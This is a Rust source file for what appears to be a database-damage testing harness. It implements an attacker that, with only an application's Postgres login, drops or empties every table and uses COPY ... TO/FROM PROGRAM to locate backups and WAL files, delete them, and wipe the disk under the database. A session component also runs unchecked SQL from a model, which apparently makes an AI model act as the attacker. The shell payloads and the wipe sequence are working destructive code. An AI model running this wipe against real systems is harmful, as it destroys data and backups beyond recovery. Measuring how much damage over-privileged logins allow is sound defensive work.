//! The attacker. It gets the agent's login and nothing else.

use std::time::{Duration, Instant};

use anyhow::{Context, Result, bail};
use serde::Serialize;
use tokio::time::{sleep, timeout};
use tokio_postgres::error::{DbError, SqlState};
use tokio_postgres::{Client, SimpleQueryMessage};

use crate::recording::Statement;
use crate::ship::{Ship, ShipLogin};
use crate::snapshot::table_name;

#[derive(Clone, Debug, Default, Serialize)]
pub struct Attack {
    /// The powers of the login that made the damage possible.
    pub access: Vec<String>,
    pub steps: Vec<Step>,
    /// Everything that was sent, to run it again later.
    #[serde(skip)]
    pub statements: Vec<Statement>,
}

#[derive(Clone, Debug, Serialize)]
pub struct Step {
    /// Time since the attack began.
    #[serde(serialize_with = "crate::verdict::seconds")]
    pub at: Duration,
    pub action: String,
    pub outcome: StepOutcome,
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum StepOutcome {
    Done {
        detail: String,
    },
    /// Postgres said this login is not allowed to.
    Refused {
        reason: String,
    },
    /// It failed for another reason, such as the server dying halfway or a new order getting in the way.
    Broken {
        reason: String,
    },
}

/// Drops the tables, hunts down the backups, then wipes the disk under the database.
#[derive(Default)]
pub struct Wipe {
    /// The pause before each step. A slower attack leaves time to react.
    pub pace: Duration,
}

pub const WIPE_ACTION: &str = "Wipe the database's disk";

/// Followed by the table's name.
pub const DELETE_ACTION: &str = "Delete every row in ";
pub const TRUNCATE_ACTION: &str = "Empty table ";
pub const SEARCH_ACTION: &str = "Search the server for backups";

/// Lists every backup folder, change log file and dump on the server. Dumps are found by their names, and
/// only where this user may change them, because Postgres itself comes with files that look like some.
const SEARCH: &str = r#"find / \( -path /proc -o -path /sys \) -prune -o -regextype posix-extended \( -name backup_label -o -regex ".*/[0-9A-F]{24}" -o -type f -writable -iregex ".*[.](dump|sql|backup|bak|tar)([.]gz)?" \) -print 2>/dev/null || true"#;

/// Empties the disk that holds the database, and only that disk. Postgres may still be writing, so it
/// tries a few times.
const WIPE_DISK: &str = r#"disk=$(df --output=target "$PGDATA" | tail -n 1); test -n "$disk" && test "$disk" != / || exit 1; for try in 1 2 3 4 5; do find "$disk" -xdev -mindepth 1 -delete && exit 0; done; exit 1"#;

impl Wipe {
    pub async fn attack(&self, login: &ShipLogin, started: Instant) -> Result<Attack> {
        let client = login.connect().await.context("the attacker could not log in")?;
        let access = own_access(&client).await?;
        let mut run = Run {
            client,
            started,
            pace: self.pace,
            steps: Vec::new(),
            statements: Vec::new(),
        };
        // Losing the connection ends the attack, whether it broke the server or somebody cut it off.
        match run.wipe().await {
            Err(error) if !run.cut_off().await => Err(error),
            _ => Ok(Attack {
                access,
                steps: run.steps,
                statements: run.statements,
            }),
        }
    }
}

struct Run {
    client: Client,
    started: Instant,
    pace: Duration,
    steps: Vec<Step>,
    statements: Vec<Statement>,
}

impl Run {
    async fn wipe(&mut self) -> Result<()> {
        // A table can be protected by rows that point to it, so try again while that still helps.
        let mut left = tables(&self.client).await?;
        while !left.is_empty() {
            let before = left.len();
            let mut blocked = Vec::new();
            for (name, quoted) in left {
                let drop = format!("drop table {quoted} cascade");
                match self.step(format!("Drop table {name}"), &drop).await? {
                    StepOutcome::Refused { .. } => {}
                    _ => continue,
                }
                let delete = format!("delete from {quoted}");
                let outcome = self.step(format!("{DELETE_ACTION}{name}"), &delete).await?;
                if matches!(outcome, StepOutcome::Done { .. }) {
                    continue;
                }
                // Emptying a table at once is a separate right, and skips triggers that guard single rows.
                if can_truncate(&self.client, &quoted).await? {
                    let truncate = format!("truncate {quoted} cascade");
                    let action = format!("{TRUNCATE_ACTION}{name}");
                    if matches!(self.step(action, &truncate).await?, StepOutcome::Done { .. }) {
                        continue;
                    }
                }
                if matches!(outcome, StepOutcome::Broken { .. }) {
                    blocked.push((name, quoted));
                }
            }
            left = if blocked.len() < before { blocked } else { vec![] };
        }

        self.send("create temp table found (path text)").await;
        let search = format!("copy found from program {}", literal(SEARCH));
        let search = self.step(SEARCH_ACTION.into(), &search).await?;
        if matches!(search, StepOutcome::Done { .. }) {
            let (folders, dumps) = backups(&self.client).await?;
            let folders = folders
                .into_iter()
                .map(|path| (format!("Delete the backup in {path}"), path));
            let dumps = dumps
                .into_iter()
                .map(|path| (format!("Delete the backup {path}"), path));
            for (action, path) in folders.chain(dumps) {
                let delete = format!("find {} -xdev -delete", shell_word(&path));
                let delete = format!("copy (select 1) to program {}", literal(&delete));
                self.step(action, &delete).await?;
            }
        }
        let wipe = format!("copy (select 1) to program {}", literal(WIPE_DISK));
        self.step(WIPE_ACTION.into(), &wipe).await.map(drop)
    }

    /// Tries one thing and records it. A repeated step replaces its earlier result.
    async fn step(&mut self, action: String, sql: &str) -> Result<StepOutcome> {
        sleep(self.pace).await;
        if self.client.is_closed() {
            bail!("the connection is closed");
        }
        let outcome = self.send(sql).await;
        self.steps.retain(|step| step.action != action);
        self.steps.push(Step {
            at: self.started.elapsed(),
            action,
            outcome: outcome.clone(),
        });
        if matches!(outcome, StepOutcome::Broken { .. }) && self.cut_off().await {
            bail!("the connection was closed");
        }
        Ok(outcome)
    }

    async fn send(&mut self, sql: &str) -> StepOutcome {
        let at = self.started.elapsed();
        let outcome = attempt(&self.client, sql).await;
        self.statements.push(sent(at, sql, &outcome));
        outcome
    }

    async fn cut_off(&self) -> bool {
        is_gone(&self.client).await
    }
}

fn sent(at: Duration, sql: &str, outcome: &StepOutcome) -> Statement {
    Statement {
        at: at.as_millis() as f64 / 1000.0,
        sql: sql.into(),
        result: outcome.into(),
    }
}

/// Whether the connection is gone. The news can arrive just after the error that caused it.
async fn is_gone(client: &Client) -> bool {
    for _ in 0..20 {
        if client.is_closed() {
            return true;
        }
        sleep(Duration::from_millis(10)).await;
    }
    false
}

/// Longest a single statement may take.
const STATEMENT_LIMIT: Duration = Duration::from_secs(20);
/// Most the server may send back over one connection.
const RESULT_LIMIT: u64 = 16 << 20;
/// How much of a result the attacker sees.
const ROWS_SHOWN: usize = 20;
const TEXT_SHOWN: usize = 1000;

/// Runs statements that nobody has checked, from a model or a recording.
pub(crate) struct Session {
    login: ShipLogin,
    /// Ends the attacker's connections. No statement ever runs with it.
    operator: ShipLogin,
    /// The server's number for the current connection.
    pid: i32,
    /// Missing when the database no longer answers.
    client: Option<Client>,
    started: Instant,
    limit: Duration,
    pub attack: Attack,
}

impl Session {
    pub async fn open(ship: &Ship, started: Instant, limit: Duration) -> Result<Self> {
        let client = log_in(&ship.app).await;
        let (client, pid) = client.context("the attacker could not log in")?;
        let access = own_access(&client).await?;
        Ok(Self {
            login: ship.app.clone(),
            operator: ship.operator.clone(),
            pid,
            client: Some(client),
            started,
            limit,
            attack: Attack {
                access,
                ..Attack::default()
            },
        })
    }

    /// Why the attack cannot go on, if so.
    pub fn over(&self) -> Option<&'static str> {
        if self.client.is_none() {
            Some("the database no longer answered")
        } else if self.started.elapsed() >= self.limit {
            Some("time was up")
        } else {
            None
        }
    }

    /// Runs one statement, records it, and returns what the attacker gets to see.
    pub async fn run(&mut self, sql: &str, seen: &mut dyn FnMut(&Step)) -> String {
        let Some(client) = &self.client else {
            return "Error: the database is gone".into();
        };
        let at = self.started.elapsed();
        let patience = STATEMENT_LIMIT.min(self.limit.saturating_sub(at));
        let (outcome, text, usable) = match timeout(patience, client.simple_query(sql)).await {
            Ok(Ok(messages)) => {
                let (detail, text) = describe_result(&messages);
                (StepOutcome::Done { detail }, text, true)
            }
            Ok(Err(error)) => match error.as_db_error() {
                Some(answer) => {
                    let reason = one_line(answer.message(), 300);
                    let text = format!("Error: {reason}");
                    let refused = answer.code() == &SqlState::INSUFFICIENT_PRIVILEGE;
                    let outcome = if refused {
                        StepOutcome::Refused { reason }
                    } else {
                        StepOutcome::Broken { reason }
                    };
                    (outcome, text, !is_gone(client).await)
                }
                None => broken("the connection broke, or the result was too large"),
            },
            Err(_) => broken("it did not finish in time"),
        };
        if !usable {
            self.hang_up().await;
            if let Ok((client, pid)) = log_in(&self.login).await {
                (self.client, self.pid) = (Some(client), pid);
            }
        }
        self.attack.statements.push(sent(at, sql, &outcome));
        let action = one_line(sql, 100);
        let step = Step { at, action, outcome };
        seen(&step);
        self.attack.steps.push(step);
        text
    }

    /// Ends the attack for good. The server would otherwise finish a statement that nobody waits for.
    pub async fn finish(mut self) -> Attack {
        self.hang_up().await;
        self.attack
    }

    async fn hang_up(&mut self) {
        self.client = None;
        // Fails if the attack took the server down, and then nothing is running either.
        if let Ok(operator) = self.operator.connect().await {
            let _ = operator
                .execute("select pg_terminate_backend($1, 5000)", &[&self.pid])
                .await;
        }
    }
}

async fn log_in(login: &ShipLogin) -> Result<(Client, i32)> {
    let client = login.connect_for(RESULT_LIMIT).await?;
    let pid = client
        .query_one("select pg_backend_pid()", &[])
        .await?
        .try_get(0)?;
    Ok((client, pid))
}

fn broken(reason: &str) -> (StepOutcome, String, bool) {
    let text = format!("Error: {reason}");
    (
        StepOutcome::Broken {
            reason: reason.into(),
        },
        text,
        false,
    )
}

/// A short count for the report, and the first rows for the attacker.
fn describe_result(messages: &[SimpleQueryMessage]) -> (String, String) {
    let (mut shown, mut rows, mut lines) = (0, 0, Vec::new());
    for message in messages {
        match message {
            SimpleQueryMessage::RowDescription(columns) => {
                let names: Vec<_> = columns.iter().map(|column| column.name()).collect();
                lines.push(names.join(" | "));
            }
            SimpleQueryMessage::Row(row) if shown < ROWS_SHOWN => {
                shown += 1;
                let values: Vec<_> = (0..row.len())
                    .map(|at| row.try_get(at).ok().flatten().unwrap_or("null"))
                    .collect();
                lines.push(values.join(" | "));
            }
            SimpleQueryMessage::CommandComplete(count) => {
                rows = *count;
                lines.push(format!("OK, {count} rows"));
            }
            _ => {}
        }
    }
    (format!("{rows} rows"), shorten(&lines.join("\n"), TEXT_SHOWN))
}

/// Text from outside, made safe to print: on one line, without control characters, and not too long.
pub(crate) fn one_line(text: &str, most: usize) -> String {
    let words = text.split(|letter: char| letter.is_whitespace() || letter.is_control());
    let words: Vec<&str> = words.filter(|word| !word.is_empty()).collect();
    shorten(&words.join(" "), most)
}

fn shorten(text: &str, most: usize) -> String {
    match text.char_indices().nth(most) {
        Some((end, _)) => format!("{}…", &text[..end]),
        None => text.into(),
    }
}

/// Every ordinary table outside Postgres's own schemas.
const TABLES: &str =
    "select c.oid, c.relname::text as name, n.nspname::text as schema, c.relowner, n.nspowner
    from pg_class c join pg_namespace n on n.oid = c.relnamespace
    where c.relkind in ('r', 'p') and not c.relispartition
      and n.nspname <> 'information_schema' and n.nspname !~ '^pg_'";

/// Each table's name for people and its quoted name for SQL.
async fn tables(client: &Client) -> Result<Vec<(String, String)>> {
    let sql = format!(
        "select schema, name, format('%I.%I', schema, name)
         from ({TABLES}) tables order by schema, name desc"
    );
    let rows = client.query(&sql, &[]).await?;
    Ok(rows
        .iter()
        .map(|row| (table_name(row.get(0), row.get(1)), row.get(2)))
        .collect())
}

async fn can_truncate(client: &Client, quoted: &str) -> Result<bool> {
    let sql = format!(
        "select coalesce(bool_or(has_table_privilege(oid, 'truncate')), false)
         from ({TABLES}) tables where format('%I.%I', schema, name) = $1"
    );
    Ok(client.query_one(&sql, &[&quoted]).await?.get(0))
}

/// The powers of the login that decide how much damage it can do.
async fn own_access(client: &Client) -> Result<Vec<String>> {
    let sql = format!(
        "select (select rolsuper from pg_roles where rolname = current_user), count(*),
                count(*) filter (where pg_has_role(relowner, 'usage')),
                count(*) filter (where has_table_privilege(oid, 'delete, truncate')),
                count(*) filter (where pg_has_role(nspowner, 'usage') and not pg_has_role(relowner, 'usage'))
         from ({TABLES}) tables"
    );
    let row = client.query_one(&sql, &[]).await?;
    let (superuser, all): (bool, i64) = (row.get(0), row.get(1));
    let (owned, deletable): (i64, i64) = (row.get(2), row.get(3));
    if superuser {
        return Ok(vec!["the app login is a database superuser".into()]);
    }
    let share = |part| {
        if part == all {
            "every table".to_string()
        } else {
            format!("{part} of {all} tables")
        }
    };
    let mut powers = Vec::new();
    if owned > 0 {
        powers.push(format!(
            "the app login owns {}, so it can drop them",
            share(owned)
        ));
    }
    let by_schema: i64 = row.get(4);
    if by_schema > 0 {
        powers.push(format!(
            "the app login owns the schema of {}, so it can drop them",
            share(by_schema)
        ));
    }
    if deletable > 0 {
        powers.push(format!(
            "the app login can delete the rows of {}",
            share(deletable)
        ));
    }
    Ok(powers)
}

async fn attempt(client: &Client, sql: &str) -> StepOutcome {
    match client.simple_query(sql).await {
        Ok(messages) => {
            let rows = messages.iter().find_map(|message| match message {
                SimpleQueryMessage::CommandComplete(rows) => Some(*rows),
                _ => None,
            });
            StepOutcome::Done {
                detail: format!("{} rows", rows.unwrap_or(0)),
            }
        }
        Err(error) => {
            let reason = error.as_db_error().map_or_else(|| error.to_string(), describe);
            if error.code() == Some(&SqlState::INSUFFICIENT_PRIVILEGE) {
                StepOutcome::Refused { reason }
            } else {
                StepOutcome::Broken { reason }
            }
        }
    }
}

/// What went wrong, without repeating text that a trigger in the database could have filled with data.
fn describe(answer: &DbError) -> String {
    // Postgres's own permission checks. They name objects and never quote rows.
    let own_words = matches!(answer.routine(), Some("aclcheck_error" | "DoCopy"));
    match answer.code() {
        _ if own_words => answer.message().to_string(),
        &SqlState::FOREIGN_KEY_VIOLATION => "other rows still point to it".into(),
        &SqlState::ADMIN_SHUTDOWN => "the login was cut off".into(),
        code => format!("Postgres error {}", code.code()),
    }
}

async fn backups(client: &Client) -> Result<(Vec<String>, Vec<String>)> {
    let live: String = client.query_one("show data_directory", &[]).await?.get(0);
    let rows = client.query("select path from found", &[]).await?;
    Ok(targets(rows.iter().map(|row| row.get(0)), &live))
}

/// The outermost backup folders, and the dumps outside them, leaving out the running database itself.
fn targets<'a>(files: impl Iterator<Item = &'a str>, live: &str) -> (Vec<String>, Vec<String>) {
    let inside = |path: &str, folder: &str| {
        path.strip_prefix(folder)
            .is_some_and(|rest| rest.starts_with('/'))
    };
    // Only dumps have an extension.
    let (dumps, parts): (Vec<&str>, Vec<&str>) = files
        .filter(|file| !inside(file, live))
        .partition(|file| file.rsplit('/').next().is_some_and(|name| name.contains('.')));
    let mut parents: Vec<&str> = parts
        .into_iter()
        .filter_map(|file| file.rsplit_once('/').map(|(folder, _)| folder))
        .filter(|folder| !folder.is_empty())
        .collect();
    parents.sort_unstable();
    let mut kept: Vec<String> = Vec::new();
    for folder in parents {
        if !kept.iter().any(|outer| outer == folder || inside(folder, outer)) {
            kept.push(folder.to_string());
        }
    }
    let mut dumps: Vec<String> = dumps
        .into_iter()
        .filter(|dump| !kept.iter().any(|folder| inside(dump, folder)))
        .map(str::to_string)
        .collect();
    dumps.sort_unstable();
    (kept, dumps)
}

fn literal(text: &str) -> String {
    format!("'{}'", text.replace('\'', "''"))
}

fn shell_word(text: &str) -> String {
    format!("'{}'", text.replace('\'', r"'\''"))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn only_backups_outside_the_live_database_are_targets() {
        let files = [
            "/data/pgdata/pg_wal/000000010000000000000004",
            "/data/pgdata/backup_label",
            "/data/pgdata-copy/backup_label",
            "/data/backups/base/pg_wal/000000010000000000000002",
            "/data/backups/base/backup_label",
            "/data/backups/wal/000000010000000000000001",
            "/data/backups/wal/000000010000000000000002",
            "/backup_label",
            "/data/pgdata/notes.sql",
            "/data/backups/base/notes.sql",
            "/srv/shop.dump",
            "/srv/shop.SQL.gz",
        ];
        let (folders, dumps) = targets(files.into_iter(), "/data/pgdata");
        assert_eq!(
            folders,
            ["/data/backups/base", "/data/backups/wal", "/data/pgdata-copy"]
        );
        assert_eq!(dumps, ["/srv/shop.SQL.gz", "/srv/shop.dump"]);
    }

    #[test]
    fn text_from_outside_is_safe_to_print() {
        assert_eq!(one_line("drop\n\ttable\u{1b}[31m a", 99), "drop table [31m a");
        assert_eq!(one_line("éééé", 2), "éé…");
        assert_eq!(one_line("éé", 2), "éé");
    }

    #[test]
    fn paths_cannot_break_out_of_their_quotes() {
        assert_eq!(shell_word("/a'b"), r"'/a'\''b'");
        assert_eq!(literal("it's"), "'it''s'");
    }
}
